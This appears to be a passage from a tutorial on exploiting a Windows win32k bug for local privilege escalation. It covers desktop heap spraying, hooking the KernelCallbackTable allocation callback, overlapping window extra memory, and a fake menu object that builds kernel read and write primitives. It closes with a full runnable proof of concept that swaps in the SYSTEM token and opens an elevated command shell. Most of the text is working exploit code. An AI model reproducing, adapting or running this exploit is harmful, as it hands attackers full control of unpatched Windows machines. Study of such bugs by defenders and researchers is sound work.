    wndclassexa.hIconSm = NULL;

    if (!RegisterClassEx(&wndclassexa))
    {
        printf("[-] Error while registering the normal class: %d\n", GetLastError());
        return 1;
    }
  
    HMENU hMenu = CreateMenu();
    printf("Set breakpoint\n");
    getchar();
    DebugBreak();
    HWND hWnd = CreateWindowEx(
        WS_EX_NOACTIVATE,
        className,
        windowName,
        WS_DISABLED,
        0, 0, 0, 0,
        NULL, hMenu,
        GetModuleHandle(NULL), NULL
        );
        
    printf("[+] Window Class structure address: %p\n", &wndclassexa);
    printf("[+] Menu Handle: %p\n", hMenu);
    printf("[+] Window Handle: %p\n", hWnd);

    printf("[+] Done.\n");
    getchar();
    return 0;
}
```

We will to understand a couple of things if we want to understand how to develop stuff like this.

We need a way to turn an `HWND` (a user handle) into a `tagWND` (a kernel pointer). `user32!IsMenu` does exactly this internally by calling an unexported routine called `HMValidateHandle`. We scan the first 256 bytes of `IsMenu` for the first `0xE8` opcode (a relative `CALL`), read the 4-byte displacement, and compute the target. That target is `HMValidateHandle`.

<img width="684" height="435" alt="image" src="https://github.com/user-attachments/assets/383e1a4f-25da-4f5d-9ce6-3f89100defb6" />

We will write the following function :

```cpp
// Required headers (becacuse they are not documented APIs):

hm_validate_t        hm_validate = NULL;
typedef PVOID (NTAPI* hm_validate_t)(HWND, int);

. . .
. . .

BOOL find_hm_validate() {
    HMODULE u32 = LoadLibraryA("user32.dll");
    if (!u32) 
    { 
	    printf("[!] user32 load failed: %lu\n", GetLastError()); 
	    return FALSE; 
    }
    
    BYTE* is_menu = (BYTE*)GetProcAddress(u32, "IsMenu");
    if (!is_menu) 
    { 
	    printf("[!] IsMenu not found\n"); 
	    return FALSE; 
    }

    ULONG slot = 0;
    for (ULONG i = 0; i < 0x100; i++) {
        if (is_menu[i] == 0xE8) { 
	        slot = i + 1; 
	        break; 
        }
    }
    if (!slot) { 
	    printf("[!] no E8 in IsMenu\n"); 
	    return FALSE; 
    }
  
    LONG rel = *(LONG*)(is_menu + slot);
    printf("[+] is_menu : 0x%p\n", is_menu);
    ULONGLONG off = ((ULONGLONG)is_menu + slot - (ULONGLONG)u32 + 4 + rel) & 0xFFFFFFFF;
    hm_validate = (hm_validate_t)((ULONGLONG)u32 + off);
    printf("[+] HMValidateHandle @ %llx\n", (ULONGLONG)hm_validate);
    return TRUE;
}
```


And what happens here is the following. We first get a the usermode address of user32.dll, then use GetProcAddress, which basically gets the address of the named function "IsMenu" inside of the target dll/driver file, which in our cases is user32.dll. 

From here, we create an empty variable as a counter to find the offset to the HMValidateHandle function. The loop will compare the first byte of each instruction starting from the IsMenu function looking for the "e8" instruction, which is "call" in assembly. Assuming it eventually finds it, we will now store the address to the call in a variable, then find the offset by finding the difference. And then finally setting the variable `hm_validate` hold it's own address.

After setting up the HMValidate function, we then need to do something new. Spraying the desktop heap.

When you call CreateWindowEx, win32k allocates the window's kernel-side tagWNDK structure on the desktop heap. Crucially, all windows created by the same process on the same desktop get packed contiguously into this heap, in creation order.

So when we do :

```c
for (int i = 0; i < 10; i++)
    win[i] = CreateWindowEx(...);
```

We get the following layout in the desktop heap :

```
desktop heap:  [tagWNDK_0][tagWNDK_1][tagWNDK_2]...[tagWNDK_9]
```

Each having the same size, same window class, and most importantly, same cbWndExtra. The reason this matters to us is because the WndExtra lives after each tagWNDK. The hook can only lie about the offset of the magic.wnd_extra. To aim it precisely at the victim field, we need to know where the victim window lives. The spray will help us get that done.

### Desktop heap spraying

When you call `CreateWindowEx`, win32k allocates the window's kernel-side `tagWNDK` structure on the desktop heap. Crucially, all windows created by the same process on the same desktop get packed contiguously into this heap, in creation order:

```
desktop heap:  [tagWNDK_0][tagWNDK_1][tagWNDK_2]...[tagWNDK_9]
```

Each having the same size, same window class, and most importantly, same cbWndExtra. The reason this matters to us is because the WndExtra lives after each tagWNDK. The hook can only lie about the offset of the magic.wnd_extra. To aim it precisely at the victim field, we need to know where the victim window lives. The spray will help us get that done.

The goal is to lay out ten windows on the desktop heap so that **one window's `WndExtra` region ends exactly where the next window's `cbWndExtra` field begins**. We size `WndExtra` to `NORMAL_EXTRA = 0x58`, which is the offset of `cbWndExtra` inside `tagWNDK`:

Made by claude, this is how it looks like :

```
win[0] tagWNDK          win[0] WndExtra (0x58 bytes)         | win[1] tagWNDK
[ ... ][cbWndExtra @+0xc8]  [..........58 bytes..........]   [ ... ][cbWndExtra @+0xc8]
                                                   ^---------+
                                            win[0].wnd_extra + 0x58
                                            lands inside win[1]'s tagWNDK,
                                            right on win[1].cbWndExtra
```

Here is how that will look like in the code :

```cpp
int spray_and_pray() {
    static BOOL registered = FALSE;
    if (!registered) {
        WNDCLASSEX wc = { sizeof(wc) };
        wc.style = CS_VREDRAW | CS_HREDRAW;
        wc.lpfnWndProc = wnd_proc;
        wc.hInstance = GetModuleHandle(NULL);

        wc.lpszClassName = normal_class;
        wc.cbWndExtra = NORMAL_EXTRA;
        if (!RegisterClassEx(&wc)) { printf("[!] register normal failed\n"); return 1; }

        wc.lpszClassName = magic_class;
        wc.cbWndExtra = MAGIC_EXTRA;
        if (!RegisterClassEx(&wc)) { printf("[!] register magic failed\n"); return 1; }

        registered = TRUE;
    }


    for (int i = 0; i < 2; i++) {
        imenu[i] = CreateMenu();
        iwin[i]  = CreateWindowEx(WS_EX_NOACTIVATE, normal_class, normal_title,
                                  WS_DISABLED, 0,0,0,0, NULL, imenu[i],
                                  GetModuleHandle(NULL), NULL);
    }


    menu[0] = CreateMenu();
    win[0]  = CreateWindowEx(WS_EX_NOACTIVATE, normal_class, normal_title,
                             WS_DISABLED, 0,0,0,0, NULL, menu[0],
                             GetModuleHandle(NULL), NULL);
    console_owner_t o = { win[0], GetCurrentProcessId(), GetCurrentThreadId() };
    nt_console_ctrl(CONSOLE_ACQUIRE_DISPLAY, &o, sizeof(o));


    for (int i = 1; i < SPRAY_N; i++) {
        menu[i] = CreateMenu();
        win[i]  = CreateWindowEx(WS_EX_NOACTIVATE, normal_class, normal_title,
                                 WS_DISABLED, 0,0,0,0, NULL, menu[i],
                                 GetModuleHandle(NULL), NULL);
    }

    for (int i = 0; i < SPRAY_N; i++) {
        kwnd[i]  = (kwnd_t*)hm_validate(win[i], 1);
        dhoff[i] = kwnd[i]->dh_off;
    }

    if (!overlap_ok) install_hook();

    for (int i = 2; i < SPRAY_N; i++) DestroyWindow(win[i]);

    CreateWindowEx(WS_EX_NOACTIVATE, magic_class, magic_title, WS_DISABLED,
                   0,0,0,0, NULL, NULL, GetModuleHandle(NULL), NULL);
    return 0;
}
```

The expected outcome here is 10 windows, where 8 will be destroyed, and then the new window (magic window) will be allocated in the place of the "third" destroyed window.

### The hook functions

The kernel calls `xxxClientAllocWindowClassExtraBytes` to ask user mode how big the new window's `WndExtra` should be. The callback table lives in the PEB, at `peb->KernelCallbackTable`.

```cpp
typedef struct { HANDLE pid; HANDLE tid; } cid_t;
typedef struct { BYTE pad[0x58]; PVOID kct; } peb_t;
typedef struct { NT_TIB tib; PVOID env; cid_t cid; PVOID rpc; PVOID tls; peb_t* peb; } teb_t;
typedef struct { ULONG_PTR reserved[123]; ULONG_PTR alloc_extra_cb; } kct_t;

alloc_extra_t orig_alloc = NULL;
BOOL hooked = FALSE;

BOOL install_hook() {
    if (hooked) return TRUE;

    teb_t* teb = (teb_t*)NtCurrentTeb();
    kct_t* kct = (kct_t*)teb->peb->kct;
    orig_alloc = (alloc_extra_t)kct->alloc_extra_cb;

    DWORD old;
    if (!VirtualProtect(kct, sizeof(kct_t), PAGE_READWRITE, &old)) {
        printf("[!] VirtualProtect failed: %lu\n", GetLastError());
        return FALSE;
    }
    kct->alloc_extra_cb = (ULONG_PTR)hook_alloc;
    hooked = TRUE;
    printf("[+] KernelCallbackTable hooked\n");
    return TRUE;
}
```


```cpp
PVOID WINAPI hook_alloc(ULONG* psize) {
    if (*psize == MAGIC_EXTRA) {
        for (int i = 2; i < SPRAY_N; i++) {
            if (kwnd[i]->cb_wnd_extra != MAGIC_EXTRA) continue;

            magic_kwnd = kwnd[i];
            magic_win  = (HWND)*(ULONG_PTR*)magic_kwnd;

            ULONGLONG dh_base = (ULONGLONG)kwnd[0] - kwnd[0]->dh_off;
            ULONGLONG from    = dh_base + kwnd[0]->wnd_extra;
            ULONGLONG to      = (ULONGLONG)kwnd[1] + 0x128;
            victim_off = to - from;
            if (victim_off >= 0x0FFFFFFF) {             // too far, retry spray
                overlap_ok = FALSE;
                return orig_alloc(psize);
            }
            overlap_ok = TRUE;

            // Flip the magic window into "console-owner" mode. this
            // forces win32k to re-call xxxClientAllocWindowClassExtraBytes.
            console_owner_t o = { magic_win, GetCurrentProcessId(), GetCurrentThreadId() };
            nt_console_ctrl(CONSOLE_ACQUIRE_DISPLAY, &o, sizeof(o));
            orig_magic_extra    = magic_kwnd->wnd_extra;   // save for cleanup
            new_magic_extra_off = dhoff[0] + 0xc8;         // the lie

            // Return the fake offset -> kernel repoints magic_win.wnd_extra.
            struct { ULONG_PTR r; ULONG_PTR u1; ULONG_PTR u2; } res = { 0 };
            res.r = new_magic_extra_off;
            nt_callback_return(&res, sizeof(res), 0);
            break;
        }
    }
    return orig_alloc(psize);
}
```

Four things happen here, in order:

***victim is for win[1]***

When the kernel asks our hooked callback for `MAGIC_EXTRA` bytes, we know it's allocating the magic window, so we look through our old spray slots (`kwnd[i]` for `i >= 2`) for one whose `cbWndExtra` already matches `MAGIC_EXTRA`. Those windows were destroyed, but their `tagWNDK` memory is still sitting on the desktop heap, and the magic window's allocation has landed right on top of one of them. So we treat that slot as `magic_win`. Next, we work out exactly how far `magic_win`'s `WndExtra` region sits from `win[1]`'s `wnd_extra` field (`win[1]`'s `tagWNDK+0x128`), a simple subtraction, target address minus source address, and store that distance as `victim_off`(offset). If the two are too far apart for `SetWindowLongPtr`'s bounds check to reach, we bail out and let the spray retry. Once we have a usable `victim_off`, we call `NtUserConsoleControl` with `CONSOLE_ACQUIRE_DISPLAY` on the magic window, which flips it into console-owner mode. This is what forces win32k to call our hook a second time. On that second call, instead of returning a real size, we return `dhoff[0] + 0xc8`: the desktop-heap offset of `win[0]`'s `cbWndExtra` field. Because the window is now in console-owner mode, the kernel doesn't treat that return value as a size at all. It treats it as a raw offset into the desktop heap, and trusts it completely, writing it straight into `magic_kwnd->wnd_extra`.

After the callback returns, `magic_win.wnd_extra` no longer points at `magic_win`'s own extra region, it points at `win[0].cbWndExtra`.

Now we need a way to actually read kernel memory, not just write to it. For this, we are going to build a fake `tagMENU` and plant it on `win[1]`.

Let's allocate it at a fixed low address first:


```cpp
fake_menu = VirtualAlloc((LPVOID)0x00000001A0000000ULL, 0x1000,
                         MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
memset(fake_menu, 0, 0x1000);
((PDWORD64)((DWORD64)fake_menu + 0x098))[0] = 0x00000001A0000200;
((PDWORD64)((DWORD64)fake_menu + 0x200))[0] = 0x00000001A0000300;
((PDWORD64)((DWORD64)fake_menu + 0x208))[0] = 0x0000000000000010;  // read length
((PDWORD64)((DWORD64)fake_menu + 0x300))[0] = 0x4545454546464646;
((PDWORD64)((DWORD64)fake_menu + 0x328))[0] = 0x00000001A0000400;
((PDWORD64)((DWORD64)fake_menu + 0x340))[0] = 0x0000000100000001;
((PDWORD64)((DWORD64)fake_menu + 0x358))[0] = 0x00000001A0000500;
((PDWORD64)((DWORD64)fake_menu + 0x428))[0] = 0x0000001000000000;
((PDWORD64)((DWORD64)fake_menu + 0x500))[0] = 0;                   // read slot
```

If you look at this closely, most of these values are just pointers to other offsets inside the same buffer. We are basically building a fake menu object by hand, field by field, so that when the kernel tries to walk it like a real menu, it follows our pointers instead and ends up where we want.

Only one field actually changes while the exploit is running, which is `+0x500`. This is the field `GetMenuBarInfo` will go read from when it's asked for menu data, and this is also where `leak_q` (we will get to it in a second) puts the address it wants to read.

Before we can plant this fake menu though, we need `SetWindowLongPtr` to be able to reach far enough into `win[1]`'s fields, so first we inflate `magic_win`'s `cbWndExtra`:

```cpp
SetWindowLong(magic_win, 0, 0x0FFFFFFF);
```

Now we flip `win[1]`'s `dwStyle` to `WS_CHILD` just long enough to write our fake menu into its menu-handle slot, then flip it right back:

```cpp
ULONGLONG w1_style_addr = (ULONGLONG)kwnd[1] + 0x18;
ULONGLONG dh_base       = (ULONGLONG)kwnd[0] - kwnd[0]->dh_off;
ULONGLONG w0_extra_addr = dh_base + kwnd[0]->wnd_extra;
ULONGLONG w1_style_idx  = w1_style_addr - w0_extra_addr;

ULONGLONG orig_w1_style = SetWindowLongPtr(win[0], (int)w1_style_idx, 0x4cc0000008000100);
ULONGLONG orig_w1_menu  = SetWindowLongPtr(win[1], GWLP_ID, (LONG_PTR)fake_menu);
SetWindowLongPtr(win[0], (int)w1_style_idx, (LONG_PTR)orig_w1_style);
```

Why `WS_CHILD`? Because on a child window, `GWLP_ID` is actually the menu-handle slot. So this call is writing our `fake_menu` pointer straight into `win[1].spmenu`. As far as windows is concerned, `win[1]` now has a perfectly normal menu attached to it. It just doesn't know that menu is a buffer we built ourselves.

now to the `leak_q` and `write_q`

Everything up to this point was just setup. These two functions right here are the actual exploit, everything else before was just getting us to a point where we can call these.

Let's start with the write side, since it's the simpler one:


```cpp
void write_q(ULONGLONG kaddr, ULONGLONG val) {
    SetWindowLongPtr(win[0], (int)victim_off, (LONG_PTR)kaddr);  
    SetWindowLongPtr(win[1], 0, (LONG_PTR)val);                 
}
```

Just two normal Win32 calls, nothing fancy. The first call uses the overlap we built previsouly to write `kaddr` into `win[0].wnd_extra`. The second call then writes `val` into `win[1]`'s WndExtra region, index 0. And because of the same overlap, `win[1]`'s WndExtra region is now wherever `win[0].wnd_extra` is pointing. So what actually happens is:

```
win[1].wnd_extra[0] = val  ==  *kaddr = val
```


Now the read side:

```cpp
void leak_q(ULONGLONG kaddr, ULONGLONG* out) {
    ((PDWORD64)((DWORD64)fake_menu + 0x500))[0] = kaddr;
    mbi.cbSize = sizeof(MENUBARINFO);   // MUST reset every call, or 0x50
    GetMenuBarInfo(win[1], OBJID_MENU, 1, &mbi);
    *out = (((ULONGLONG)((ULONG)mbi.rcBar.bottom - (ULONG)mbi.rcBar.top) << 32) & 0xFFFFFFFF00000000ULL)
         + (((ULONG)mbi.rcBar.right - (ULONG)mbi.rcBar.left) & 0xFFFFFFFFULL);
}
```

We take whatever address we want to read, `kaddr`, and stick it into our fake menu's read slot at `+0x500`. Then we just call the Win32 `GetMenuBarInfo` on `win[1]`. Since `win[1].spmenu` points at our fake menu, the kernel walks it, finds the pointer at `+0x500`, and dutifully reads 8 bytes from whatever address is sitting there.

Now the question is, how does it hand those 8 bytes back to us? `MENUBARINFO` doesn't have an 8  byte field to return data in. So the kernel ends up stuffing it into a `RECT`, since that's the biggest thing in the struct:

- low 4 bytes end up in `rcBar.right - rcBar.left`
- high 4 bytes end up in `rcBar.bottom - rcBar.top`

One thing that will absolutely ruin your day if you forgot about, `mbi.cbSize` has to be set before every single call. If you forget it, `GetMenuBarInfo` just quietly does nothing and leaves `rcBar` full of garbage. That garbage then looks like a valid kernel pointer to us, we dereference it on the next `leak_q` call, and the machine bugchecks with `PAGE_FAULT_IN_NONPAGED_AREA` (`0x50`).  *Learned that one the hard way.*

Anyways, we then finally call it a day by using our beloved data-only attack :

```cpp
    ULONGLONG cur = k_eproc, sys_eproc = 0;
    while (TRUE) {
        ULONGLONG link;
        leak_q(cur + EPROC_LINKS - 0x48, &link);
        ULONGLONG next = link - EPROC_LINKS;
        ULONGLONG pid;
        leak_q(next + EPROC_PID - 0x48, &pid);
        if (pid == SYSTEM_PID) { sys_eproc = next; break; }
        cur = next;
        if (cur == k_eproc) { printf("[!] walked back to us\n"); break; }
    }
    if (!sys_eproc) { printf("[!] System not found\n"); return 1; }
    printf("[+] System EPROCESS @ %llx\n", sys_eproc);
    ULONGLONG sys_token;
    leak_q(sys_eproc + EPROC_TOKEN - 0x48, &sys_token);
    printf("[+] System token  = %llx\n", sys_token);
    write_q(k_eproc + EPROC_TOKEN, sys_token);
    printf("[+] Token swapped\n");
```

If we run this, we will get the following "view" :

<img width="1173" height="572" alt="image" src="https://github.com/user-attachments/assets/9e7ef422-8663-4262-8fdf-d03df7ec6a6e" />

Here is the full poc :

```cpp
#ifndef UNICODE
#define UNICODE
#endif
#ifndef _UNICODE
#define _UNICODE
#endif
  
#include <windows.h>
#include <cstring>
#include <cstdio>
#pragma comment(lib, "user32.lib")
  

#define NORMAL_EXTRA   0x58    
#define MAGIC_EXTRA    0x68    // larger size that triggers the callback realloc
#define SPRAY_N        10    
#define KTHREAD_PROC   0x220   // _KTHREAD.Process
#define EPROC_PID      0x440   // _EPROCESS.UniqueProcessId
#define EPROC_LINKS    0x448   // _EPROCESS.ActiveProcessLinks
#define EPROC_TOKEN    0x4b8   // _EPROCESS.Token (EX_FAST_REF)
#define SYSTEM_PID     4
  
typedef struct {
    HWND      hwnd;            // +0x000  back-handle
    ULONG     dh_off;          // +0x008  offset from desktop-heap base to this obj
    BYTE      pad1[0xbc];
    DWORD     cb_wnd_extra;    // +0x0c8  size of the WndExtra region
    BYTE      pad2[0x5c];
    ULONGLONG wnd_extra;       // +0x128  kernel VA of this window's WndExtra
} kwnd_t;

typedef struct { HANDLE pid; HANDLE tid; } cid_t;
typedef struct { BYTE pad[0x58]; PVOID kct; } peb_t;
typedef struct { NT_TIB tib; PVOID env; cid_t cid; PVOID rpc; PVOID tls; peb_t* peb; } teb_t;
typedef struct { ULONG_PTR reserved[123]; ULONG_PTR alloc_extra_cb; } kct_t;
  
typedef struct { HWND hwnd; ULONG pid; ULONG tid; } console_owner_t;
enum { CONSOLE_ACQUIRE_DISPLAY = 6 };
typedef NTSTATUS (WINAPI* nt_console_ctrl_t)(int, PVOID, ULONG);
typedef NTSTATUS (WINAPI* nt_callback_return_t)(PVOID, ULONG, NTSTATUS);
typedef PVOID (NTAPI* hm_validate_t)(HWND, int);
typedef PVOID (WINAPI* alloc_extra_t)(ULONG*);

HWND     win[SPRAY_N];
HMENU    menu[SPRAY_N];
kwnd_t*  kwnd[SPRAY_N];
ULONG    dhoff[SPRAY_N];
HWND     iwin[2];
HMENU    imenu[2];

  

HWND      magic_win = NULL;
kwnd_t*   magic_kwnd = NULL;
ULONGLONG orig_magic_extra = 0;
ULONG     new_magic_extra_off = 0;
BOOL      hooked = FALSE;
BOOL      overlap_ok = FALSE;
LPVOID      fake_menu = NULL;
MENUBARINFO mbi;
ULONGLONG   victim_off = 0;   // SetWindowLongPtr index into the overlap

hm_validate_t        hm_validate = NULL;
alloc_extra_t        orig_alloc = NULL;
nt_console_ctrl_t    nt_console_ctrl = NULL;
nt_callback_return_t nt_callback_return = NULL;

static const WCHAR normal_class[] = L"normalClass";
static const WCHAR normal_title[] = L"normalWindow";
static const WCHAR magic_class[]  = L"magicClass";
static const WCHAR magic_title[]  = L"MagicWindow";
  
LRESULT CALLBACK wnd_proc(HWND h, UINT m, WPARAM w, LPARAM l) {
    return DefWindowProc(h, m, w, l);
}
  

BOOL find_hm_validate() {
    HMODULE u32 = LoadLibraryA("user32.dll");
    if (!u32) { printf("[!] user32 load failed: %lu\n", GetLastError()); return FALSE; }
    BYTE* is_menu = (BYTE*)GetProcAddress(u32, "IsMenu");
    if (!is_menu) { printf("[!] IsMenu not found\n"); return FALSE; }
    ULONG slot = 0;
    for (ULONG i = 0; i < 0x100; i++) {
        if (is_menu[i] == 0xE8) { slot = i + 1; break; }
    }
    if (!slot) { printf("[!] no E8 in IsMenu\n"); return FALSE; }
    printf("[+] is_menu : 0x%p\n", is_menu);
    LONG rel = *(LONG*)(is_menu + slot);
    ULONGLONG off = ((ULONGLONG)is_menu + slot - (ULONGLONG)u32 + 4 + rel) & 0xFFFFFFFF;
    hm_validate = (hm_validate_t)((ULONGLONG)u32 + off);
    printf("[+] HMValidateHandle @ %llx\n", (ULONGLONG)hm_validate);
    return TRUE;
}

  

PVOID WINAPI hook_alloc(ULONG* psize) {
    if (*psize == MAGIC_EXTRA) {
        for (int i = 2; i < SPRAY_N; i++) {
            if (kwnd[i]->cb_wnd_extra != MAGIC_EXTRA) continue;
            magic_kwnd = kwnd[i];
            magic_win  = (HWND)*(ULONG_PTR*)magic_kwnd;

            ULONGLONG dh_base = (ULONGLONG)kwnd[0] - kwnd[0]->dh_off;
            ULONGLONG from    = dh_base + kwnd[0]->wnd_extra;
            ULONGLONG to      = (ULONGLONG)kwnd[1] + 0x128;
            victim_off = to - from;
            if (victim_off >= 0x0FFFFFFF) {             // too far, retry spray
                overlap_ok = FALSE;
                return orig_alloc(psize);
            }
            overlap_ok = TRUE;

            console_owner_t o = { magic_win, GetCurrentProcessId(), GetCurrentThreadId() };
            nt_console_ctrl(CONSOLE_ACQUIRE_DISPLAY, &o, sizeof(o));
            orig_magic_extra    = magic_kwnd->wnd_extra;
            new_magic_extra_off = dhoff[0] + 0xc8;

            struct { ULONG_PTR r; ULONG_PTR u1; ULONG_PTR u2; } res = { 0 };
            res.r = new_magic_extra_off;
            nt_callback_return(&res, sizeof(res), 0);
            break;
        }
    }

    return orig_alloc(psize);
}

  
BOOL install_hook() {
    if (hooked) return TRUE;
    teb_t* teb = (teb_t*)NtCurrentTeb();
    kct_t* kct = (kct_t*)teb->peb->kct;
    orig_alloc = (alloc_extra_t)kct->alloc_extra_cb;

    DWORD old;
    if (!VirtualProtect(kct, sizeof(kct_t), PAGE_READWRITE, &old)) {
        printf("[!] VirtualProtect failed: %lu\n", GetLastError()); return FALSE;
    }
    kct->alloc_extra_cb = (ULONG_PTR)hook_alloc;
    hooked = TRUE;
    printf("[+] KernelCallbackTable hooked\n");
    return TRUE;
}

  

int spray_and_pray() {
    static BOOL registered = FALSE;
    if (!registered) {
        WNDCLASSEX wc = { sizeof(wc) };
        wc.style = CS_VREDRAW | CS_HREDRAW;
        wc.lpfnWndProc = wnd_proc;
        wc.hInstance = GetModuleHandle(NULL);
        wc.lpszClassName = normal_class;
        wc.cbWndExtra = NORMAL_EXTRA;
        if (!RegisterClassEx(&wc)) { printf("[!] register normal failed\n"); return 1; }
        wc.lpszClassName = magic_class;
        wc.cbWndExtra = MAGIC_EXTRA;
        if (!RegisterClassEx(&wc)) { printf("[!] register magic failed\n"); return 1; }
        registered = TRUE;
    }

    for (int i = 0; i < 2; i++) {
        imenu[i] = CreateMenu();
        iwin[i]  = CreateWindowEx(WS_EX_NOACTIVATE, normal_class, normal_title,
                                  WS_DISABLED, 0,0,0,0, NULL, imenu[i],
                                  GetModuleHandle(NULL), NULL);
    }

    menu[0] = CreateMenu();
    win[0]  = CreateWindowEx(WS_EX_NOACTIVATE, normal_class, normal_title,
                             WS_DISABLED, 0,0,0,0, NULL, menu[0],
                             GetModuleHandle(NULL), NULL);
    console_owner_t o = { win[0], GetCurrentProcessId(), GetCurrentThreadId() };
    nt_console_ctrl(CONSOLE_ACQUIRE_DISPLAY, &o, sizeof(o));
  

    for (int i = 1; i < SPRAY_N; i++) {
        menu[i] = CreateMenu();
        win[i]  = CreateWindowEx(WS_EX_NOACTIVATE, normal_class, normal_title,
                                 WS_DISABLED, 0,0,0,0, NULL, menu[i],
                                 GetModuleHandle(NULL), NULL);
    }

  

    for (int i = 0; i < SPRAY_N; i++) {
        kwnd[i]  = (kwnd_t*)hm_validate(win[i], 1);
        dhoff[i] = kwnd[i]->dh_off;
    }

  

    if (!overlap_ok) install_hook();

    for (int i = 2; i < SPRAY_N; i++) DestroyWindow(win[i]);

    CreateWindowEx(WS_EX_NOACTIVATE, magic_class, magic_title, WS_DISABLED,
                   0,0,0,0, NULL, NULL, GetModuleHandle(NULL), NULL);
    return 0;
}

  

void leak_q(ULONGLONG kaddr, ULONGLONG* out) {
    ((PDWORD64)((DWORD64)fake_menu + 0x500))[0] = kaddr;
    mbi.cbSize = sizeof(MENUBARINFO);   // MUST reset every call, or 0x50
    GetMenuBarInfo(win[1], OBJID_MENU, 1, &mbi);
    *out = (((ULONGLONG)((ULONG)mbi.rcBar.bottom - (ULONG)mbi.rcBar.top) << 32) & 0xFFFFFFFF00000000ULL)
         + (((ULONG)mbi.rcBar.right - (ULONG)mbi.rcBar.left) & 0xFFFFFFFFULL);
}

void write_q(ULONGLONG kaddr, ULONGLONG val) {
    SetWindowLongPtr(win[0], (int)victim_off, (LONG_PTR)kaddr);
    SetWindowLongPtr(win[1], 0, (LONG_PTR)val);
}

  

int main() {
    if (!find_hm_validate()) return 1;
    HMODULE ntdll  = LoadLibraryA("ntdll.dll");
    HMODULE win32u = LoadLibraryA("win32u.dll");

    if (!ntdll || !win32u) { printf("[!] ntdll/win32u load failed\n"); return 1; }

    nt_console_ctrl   = (nt_console_ctrl_t)GetProcAddress(win32u, "NtUserConsoleControl");
    nt_callback_return = (nt_callback_return_t)GetProcAddress(ntdll, "NtCallbackReturn");
    if (!nt_console_ctrl || !nt_callback_return) {
        printf("[!] failed to resolve ntdll/win32u funcs\n"); return 1;
    }

    spray_and_pray();
    while (!overlap_ok) {
        for (int i = 0; i < 2; i++) { DestroyMenu(imenu[i]); DestroyWindow(iwin[i]); }
        for (int i = 1; i < SPRAY_N; i++) { DestroyMenu(menu[i]); DestroyWindow(win[i]); }
        DestroyWindow(magic_win);
        spray_and_pray();

    }


    printf("[+] Press ENTER to trigger the exploit!\n");
    getchar();
    printf("[+] overlap ok. magic_kwnd=%p victim_off=%lx\n", magic_kwnd, victim_off);

  

    fake_menu = VirtualAlloc((LPVOID)0x00000001A0000000ULL, 0x1000,

                             MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

    if (!fake_menu) { printf("[!] VirtualAlloc fake menu failed: %lu\n", GetLastError()); return 1; }

    memset(fake_menu, 0, 0x1000);
    ((PDWORD64)((DWORD64)fake_menu + 0x098))[0] = 0x00000001A0000200;
    ((PDWORD64)((DWORD64)fake_menu + 0x200))[0] = 0x00000001A0000300;
    ((PDWORD64)((DWORD64)fake_menu + 0x208))[0] = 0x0000000000000010;  // read length
    ((PDWORD64)((DWORD64)fake_menu + 0x300))[0] = 0x4545454546464646;
    ((PDWORD64)((DWORD64)fake_menu + 0x328))[0] = 0x00000001A0000400;
    ((PDWORD64)((DWORD64)fake_menu + 0x340))[0] = 0x0000000100000001;
    ((PDWORD64)((DWORD64)fake_menu + 0x358))[0] = 0x00000001A0000500;
    ((PDWORD64)((DWORD64)fake_menu + 0x428))[0] = 0x0000001000000000;
    ((PDWORD64)((DWORD64)fake_menu + 0x500))[0] = 0;                   // read slot

  

    SetWindowLong(magic_win, 0, 0x0FFFFFFF);

    ULONGLONG w1_style_addr = (ULONGLONG)kwnd[1] + 0x18;
    ULONGLONG dh_base       = (ULONGLONG)kwnd[0] - kwnd[0]->dh_off;
    ULONGLONG w0_extra_addr = dh_base + kwnd[0]->wnd_extra;
    ULONGLONG w1_style_idx  = w1_style_addr - w0_extra_addr;
    ULONGLONG orig_w1_style = SetWindowLongPtr(win[0], (int)w1_style_idx, 0x4cc0000008000100);
    ULONGLONG orig_w1_menu  = SetWindowLongPtr(win[1], GWLP_ID, (LONG_PTR)fake_menu);
    SetWindowLongPtr(win[0], (int)w1_style_idx, (LONG_PTR)orig_w1_style);

  
    ULONGLONG k_wnd, k_unk1, k_thread, k_eproc;
    leak_q((ULONGLONG)orig_w1_menu + 0x50 - 0x48, &k_wnd);
    printf("[+] tagWND[1]     @ %llx\n", k_wnd);
    leak_q(k_wnd + 0x10 - 0x48, &k_unk1);
    leak_q(k_unk1 - 0x48, &k_thread);
    printf("[+] KTHREAD       @ %llx\n", k_thread);
    leak_q(k_thread + KTHREAD_PROC - 0x48, &k_eproc);

    printf("[+] our EPROCESS  @ %llx\n", k_eproc);  
    ULONGLONG cur = k_eproc, sys_eproc = 0;
    while (TRUE) {
        ULONGLONG link;
        leak_q(cur + EPROC_LINKS - 0x48, &link);
        ULONGLONG next = link - EPROC_LINKS;
        ULONGLONG pid;
        leak_q(next + EPROC_PID - 0x48, &pid);
        if (pid == SYSTEM_PID) { sys_eproc = next; break; }
        cur = next;
        if (cur == k_eproc) { printf("[!] walked back to us\n"); break; }
    }
    if (!sys_eproc) { printf("[!] System not found\n"); return 1; }
    printf("[+] System EPROCESS @ %llx\n", sys_eproc);
    ULONGLONG sys_token;
    leak_q(sys_eproc + EPROC_TOKEN - 0x48, &sys_token);
    printf("[+] System token  = %llx\n", sys_token);
    write_q(k_eproc + EPROC_TOKEN, sys_token);
    printf("[+] Token swapped\n");
    ULONGLONG k_unk2, k_dh;

    leak_q(k_wnd + 0x18 - 0x48, &k_unk2);
    leak_q(k_unk2 + 0x80 - 0x48, &k_dh);
    SetWindowLongPtr(win[0], (int)victim_off,
                     (LONG_PTR)(k_dh + magic_kwnd->dh_off + 0x128));
    SetWindowLong(magic_win, 0, NORMAL_EXTRA);
    SetWindowLongPtr(win[1], 0, (LONG_PTR)orig_magic_extra);


    printf("[+] Done. Spawning SYSTEM cmd...\n");
    Sleep(500);
    system("start cmd.exe");
    return 0;
}
```
